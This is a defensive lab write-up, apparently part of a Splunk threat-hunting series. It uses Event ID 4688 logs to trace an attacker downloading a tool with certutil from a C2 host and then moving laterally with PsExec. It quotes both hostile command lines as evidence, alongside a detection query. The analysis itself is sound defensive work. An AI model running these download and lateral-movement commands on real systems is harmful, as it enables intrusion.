# 05 - Command & Control (C2) Tool Transfer & Lateral Movement

## 1. Objective
The objective of this investigation is to detect external tool transfers via Living-off-the-Land Binaries (LOLBins) and lateral movement across the internal network by analyzing Windows Process Creation events (`Event ID 4688`) in Splunk.

---

## 2. Event ID 4688 - C2 Tool Transfer & Lateral Movement Execution
**Description:** Event ID `4688` captures suspicious command-line invocations of native Windows utilities (`certutil.exe`) and remote administration tools (`psexec.exe`) spawned by `cmd.exe`.

### SPL Query
```spl
source="windows_security_logs.csv" event_id="4688" (process_name="certutil.exe" OR process_name="psexec.exe") 
| table _time, workstation, user, parent_process, process_name, command_line, description
```

---

## 3. Investigation Findings

### A. Ingress Tool Transfer via `certutil.exe` (LOLBin Abuse)
* **Timestamp:** `2024-03-15 03:30:00.468 AM`
* **User & Source Host:** `rthompson` on `WIN-FIN-001`
* **Process Chain:** `cmd.exe` -> `certutil.exe`
* **Command Line:** `-urlcache -split -f http://203.0.113 C:\tool.exe`
* **Impact:** Abused the legitimate Windows certificate utility (`certutil.exe`) to download an external malicious executable (`tool.exe`) from the attacker's C2 server (`203.0.113.50`) and save it directly to `C:\tool.exe`.

### B. Lateral Movement via `psexec.exe`
* **Timestamp:** `2024-03-15 03:45:00.468 AM` (15 minutes after tool transfer)
* **User & Source Host:** `rthompson` on `WIN-FIN-001`
* **Process Chain:** `cmd.exe` -> `psexec.exe`
* **Command Line:** `\\10.10.2.103 cmd.exe`
* **Impact:** Used Sysinternals `PsExec` to remotely spawn an interactive Command Prompt (`cmd.exe`) on another internal host (`10.10.2.103`), confirming active lateral movement within the `ACEPTECH` network.

---

## 4. Key Observation
* The attacker consistently leveraged the same external C2 IP (`203.0.113.50`) across multiple stages—initial brute force (`4625`), PowerShell payload delivery, and `certutil.exe` tool staging.
* By abusing built-in Windows binaries (`certutil.exe`) and standard administrative tools (`psexec.exe`), the attacker minimized custom malware footprints while expanding access from `WIN-FIN-001` (`10.10.2.101`) to `10.10.2.103`.

---

## 5. Conclusion & Next Steps
* Full post-exploitation progression—from external tool staging to internal lateral movement—was confirmed.
* **Next Investigation Step:** Compile the end-to-end attack timeline, map all findings to the **MITRE ATT&CK Framework**, and document containment/remediation actions.

---

## 6. Evidence
![C2 Tool Transfer and Lateral Movement](../screenshots/15-Event-ID-4688-C2-Lateral-Movement.png)
